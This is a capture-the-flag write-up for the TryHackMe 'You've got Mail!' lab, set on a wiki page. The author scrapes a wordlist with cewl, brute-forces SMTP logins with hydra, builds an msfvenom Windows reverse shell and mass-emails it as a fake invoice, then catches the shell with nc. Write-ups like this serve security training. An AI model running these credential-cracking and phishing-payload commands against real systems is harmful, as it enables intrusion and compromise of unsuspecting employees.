Welcome to the ctf_write_ups wiki!

# Try hack me: You've got Mail!
In this task we are a pen tester performing a security assessment for **Brik**. We are permitted to perform active assessment on ip `10.10.200.165` and passive reconnaissance on **brownbrick.co**. 

After accessing the website brownbrick.co there isn't much we can use until we get to the "Our Team" tab (https://brownbrick.co/menu.html). This page contains the companies team members name along with their emails which we will jot down. Next we can start scanning the IP 10.10.200.165 with nmap to see any point of entries. 
`nmap 10.10.200.165` 

![image](https://github.com/user-attachments/assets/00ffcfb5-59a8-4353-8543-9f45d1760546)

The nmap results show that 3 mail mail server ports are open, port 25 - smtp, port - 110 pop3 and port 143 - imap. There are other ports open with potentially exploit services like msrpc and rdp but given the name of this challenge we will stick to the email services. Also note that the presence of port 3389 - rdp  and port 445- smb means that the machine is likely a windows server OS. Port 587 - submission, looks interesting, after some googling it is a preferred port for smtp services because it requires authentication and encryption.

Now that we have both an email list of some employees and the port for the email service, all we need is a password. Some options that we have are randomly guessing, use a premade wordlist, google their names for social media to create a wordlist, search the darkweb for data leaks or create a password list with a tool that scrapes a website (https://security.packt.com/4-tools-to-create-your-own-custom-wordlist/). In this case we will use `cewl `to generate a wordlist to crack the emails that we got. 
`cewl --lowercase brownbrick.co > passwordlist.txt`

Now that we got to email names, email port for smtp, and a password list we can utilize `hydra` to crack the email password pair to an email as a legitimate user. 
`hydra -P passwordlist.txt -L emails.txt 10.10.200.165 smtp -s 587`

Next we can craft a payload with `msfvenom` which we will attach to the email in hopes some unsuspecting user clicks on it. Upon clicking it will send a reverse shell back to our machine so that we have access. We also assigned the LPORT value to 443 so the outgoing connection seems legitimate in that it is accessing a web server. 

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.132.21 LPORT=443 -f exe -o shell.exe`

The code below is using some linux scripting. It will iterate all of the lines in our email list and do a `sendemail` command to each email as "lhedvig@brownbrick.co" with the malicious payload "shell.exe" as an attachment to the destination 10.10.200.165:25 and passing the credentials with -xu and -xp. 

`for email in $(cat emails.txt); do sendemail -f "lhedvig@brownbrick.co" -t "$email" -u "Hello" -m "invoice attached" -a shell.exe -s 10.10.200.165:25 -xu "lhedvig@brownbrick.co" -xp "bricks"; done`

Before we send the emails we should set up a listening connection on our machine with `rlwrap nc -lvnp 443`

After waiting patiently we get a shell! To find the first flag we just `cd` to wrohit's desktop.










